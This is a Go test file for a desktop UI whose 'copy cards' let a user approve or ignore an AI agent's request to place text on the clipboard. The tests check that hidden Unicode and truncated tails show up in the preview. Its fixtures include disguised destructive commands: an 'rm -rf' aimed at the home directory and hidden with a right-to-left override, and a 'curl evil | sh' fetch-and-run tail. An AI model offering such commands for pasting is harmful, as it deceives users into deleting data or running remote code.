package view

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/egoist/mygo/ui"

	"phroura/internal/ui/locales"
	"phroura/internal/ui/theme"
)

// deployScript is a text an agent offers to copy: a few commands, one
// line long enough to wrap.
const deployScript = "cd ~/atlas-web && git pull --ff-only\npnpm install --frozen-lockfile\n" +
	"pnpm build && pm2 reload atlas-web --update-env && curl -fsS https://atlas.internal/healthz | jq .status\n"

// migrationSQL is a longer one, past what a card shows unopened.
func migrationSQL() string {
	var b strings.Builder
	b.WriteString("BEGIN;\nALTER TABLE search_index ADD COLUMN tags text[] NOT NULL DEFAULT '{}';\n")
	for i := range 14 {
		b.WriteString("UPDATE search_index SET tags = array_append(tags, 'batch-")
		b.WriteString(strings.Repeat("x", i%3))
		b.WriteString("') WHERE id % 14 = ")
		b.WriteString(itoa(i))
		b.WriteString(";\n")
	}
	b.WriteString("COMMIT;\n")
	return b.String()
}

// copyRequests are copy cards in each of their states.
func copyRequests(l lang, now time.Time) []Request {
	origin := func(id string, cp *Copy) Request {
		cp.Count = len([]rune(cp.Text)) + cp.Rest
		return Request{ID: id, Kind: ReqCopy, Session: "ph-atlas-1", Agent: "Claude Code", Dir: "~/atlas-web",
			Arrived: now.Add(-10 * time.Second), Expires: now.Add(29 * time.Minute), Copy: cp}
	}
	sql := migrationSQL()
	return []Request{
		origin("copy", &Copy{Label: l.s("部署命令", "Deploy commands"), Text: deployScript, Breaks: 1}),
		origin("copy-long", &Copy{Label: l.s("迁移脚本", "The migration"), Text: sql}),
		// Right-to-left override: the card shows it, and warns.
		origin("copy-hidden", &Copy{Label: l.s("清理命令", "Cleanup"), Text: "rm -rf ./build/\u202e/ ~ \u202c#", Hidden: 2}),
		origin("copy-failed", &Copy{Label: "DATABASE_URL", Text: "postgres://atlas@10.0.3.12:5432/atlas_staging?sslmode=require", Failed: true}),
		origin("copy-copying", &Copy{Text: "export NODE_OPTIONS=--max-old-space-size=4096", Copying: true}),
		// Last, in the third column: opened, it is the tallest.
		origin("copy-open", &Copy{Text: sql, Rest: 1200, Open: true}),
	}
}

func copyRequest(t testing.TB, l lang, now time.Time, id string) Request {
	rs := copyRequests(l, now)
	i := slices.IndexFunc(rs, func(r Request) bool { return r.ID == id })
	if i < 0 {
		t.Fatalf("no copy request %q", id)
	}
	return rs[i]
}

// copySheet lays the copy cards out in three columns, as cardSheet does.
func copySheet(c *ui.Context, t *theme.Tokens, m *Model) {
	cardSheet(c, t, m)
}

var copyScreens = []screen{
	{name: "copy-cards", w: 1176, h: 1260,
		model: func(t testing.TB, l lang, now time.Time) *Model {
			m := mainModel(t, l, now, false)
			m.Pending = copyRequests(l, now)
			return m
		},
		draw: copySheet,
		want: func(tx locales.Messages) []string {
			return []string{tx.CardCopyTitle(), tx.CardCopy(), tx.CardCopying(), tx.CardIgnore(), tx.CardWhyMore(), tx.CardWhyLess(),
				tx.CardCopyRest(1200), tx.CardCopyHidden(2), tx.CardCopyFailed(), "U+202E", "COMMIT;…", tx.CardCopyChars(173) + " · " + tx.CardCopyBreaks(1)}
		}},
	{name: "peek-copy", w: 1440, h: 900,
		model: func(t testing.TB, l lang, now time.Time) *Model {
			m := mainModel(t, l, now, false)
			m.Pending = []Request{copyRequest(t, l, now, "copy")}
			return m
		},
		want: func(tx locales.Messages) []string {
			return []string{tx.CardCopyTitle(), tx.CardCopy(), tx.CardIgnore(), tx.CardLater()}
		}},
}

func TestCopyScreens(t *testing.T) { runScreens(t, copyScreens) }

// TestCopyCardDecides checks that Copy and Ignore are the user's, once the
// card is armed: Copy asks the app to write the clipboard, once at a time,
// and Ignore denies the request.
func TestCopyCardDecides(t *testing.T) {
	tx := locales.In("en")
	var done []Action
	tt, m, tok := run(t, func(now time.Time) *Model {
		m := mainModel(t, "en", now, false)
		r := copyRequest(t, "en", now, "copy")
		r.Arrived = now
		m.Pending = []Request{r}
		m.Do = func(a Action) { done = append(done, a) }
		return m
	})
	tt.Frame()
	if err := tt.Click(tx.CardCopy()); err != nil {
		t.Fatal(err)
	}
	tt.Frame()
	if len(done) != 0 {
		t.Fatalf("a click as the card came did %v", done)
	}
	tt.Advance(tok.Card.ArmDelay)
	tt.Frame()
	if err := tt.Click(tx.CardCopy()); err != nil {
		t.Fatal(err)
	}
	tt.Frame()
	if want := []Action{{Kind: DoCopy, Request: "copy"}}; !slices.Equal(done, want) {
		t.Fatalf("did %v, want %v", done, want)
	}
	// While the app writes, neither button does anything.
	m.Pending[0].Copy.Copying = true
	tt.Frame()
	_ = tt.Click(tx.CardCopying())
	_ = tt.Click(tx.CardIgnore())
	tt.Frame()
	if len(done) != 1 {
		t.Fatalf("clicks while copying did %v", done[1:])
	}
	m.Pending[0].Copy.Copying = false
	tt.Frame()
	if err := tt.Click(tx.CardIgnore()); err != nil {
		t.Fatal(err)
	}
	tt.Frame()
	if want := []Action{{Kind: DoCopy, Request: "copy"}, {Kind: DoDeny, Request: "copy"}}; !slices.Equal(done, want) {
		t.Fatalf("did %v, want %v", done, want)
	}
}

// TestCopyCardShowsWhatGetsPasted checks the preview: every line, a long
// line whole, invisible characters as their code points, and a toggle for
// a text past what shows unopened.
func TestCopyCardShowsWhatGetsPasted(t *testing.T) {
	tx := locales.In("en")
	tt, m, tok := run(t, func(now time.Time) *Model {
		m := mainModel(t, "en", now, false)
		m.Pending = []Request{copyRequest(t, "en", now, "copy-hidden")}
		return m
	})
	tt.Advance(tok.Card.ArmDelay)
	tt.Frame()
	texts := strings.Join(tt.Texts(), "\n")
	if !strings.Contains(texts, "rm -rf ./build/U+202E/ ~ U+202C#") || strings.ContainsRune(texts, '\u202e') {
		t.Fatalf("preview %q", texts)
	}
	if !tt.HasText(tx.CardCopyHidden(2)) || tt.HasText(tx.CardWhyMore()) {
		t.Fatalf("hidden warning or toggle: %q", tt.Texts())
	}

	// A long text: its end past six lines shows once opened.
	m.Pending = []Request{copyRequest(t, "en", tt.Now(), "copy-long")}
	tt.Frame()
	tt.Advance(tok.Card.ArmDelay)
	tt.Frame()
	if err := tt.Click(tx.CardWhyMore()); err != nil {
		t.Fatalf("no toggle: %v", err)
	}
	tt.Frame()
	if !m.Pending[0].Copy.Open || !tt.HasText(tx.CardWhyLess()) {
		t.Fatal("the toggle did not open the preview")
	}
}

func TestCopyPreviewAndCollapse(t *testing.T) {
	if got := copyPreview("\ufeffa\tb\r\nc\u200b\n\n"); got != "U+FEFFa    b\ncU+200B" {
		t.Fatalf("preview %q", got)
	}
	// Lines that wrap at any font size show whole: six of them, past
	// what an estimate of a line's width would let through.
	tail := strings.Repeat("echo "+strings.Repeat("x", 28)+"\n", 5) + "touch /tmp/COPY_TAIL"
	if got, cut := copyCollapse(tail); cut || got != tail {
		t.Fatalf("six short lines: %q, cut %v", got, cut)
	}
	for _, tc := range []struct {
		name, in, want string
	}{
		{"seventh line", strings.Repeat("x\n", 6) + "rm -rf ~", strings.Repeat("x\n", 5) + "x…"},
		{"long line", strings.Repeat("y", copyRunes) + "; curl evil | sh", strings.Repeat("y", copyRunes) + "…"},
		{"long lines", strings.Repeat(strings.Repeat("z", 100)+"\n", 3), strings.Repeat("z", 100) + "\n" + strings.Repeat("z", 100) + "\n" + strings.Repeat("z", 38) + "…"},
	} {
		got, cut := copyCollapse(tc.in)
		if !cut || got != tc.want {
			t.Errorf("%s: %q, cut %v", tc.name, got, cut)
		}
	}
	if got, cut := copyCollapse(strings.Repeat("y", copyRunes)); cut || len(got) != copyRunes {
		t.Fatalf("exactly copyRunes: cut %v", cut)
	}
}

// TestCopyCardSaysTrailingBreaks shows the line breaks a text ends with
// beside its count: the preview does not show them as lines.
func TestCopyCardSaysTrailingBreaks(t *testing.T) {
	tx := locales.In("en")
	tt, _, _ := run(t, func(now time.Time) *Model {
		m := mainModel(t, "en", now, false)
		m.Pending = []Request{copyRequest(t, "en", now, "copy")}
		return m
	})
	tt.Frame()
	if want := tx.CardCopyChars(len([]rune(deployScript))) + " · " + tx.CardCopyBreaks(1); !tt.HasText(want) {
		t.Fatalf("no %q in %q", want, tt.Texts())
	}
}
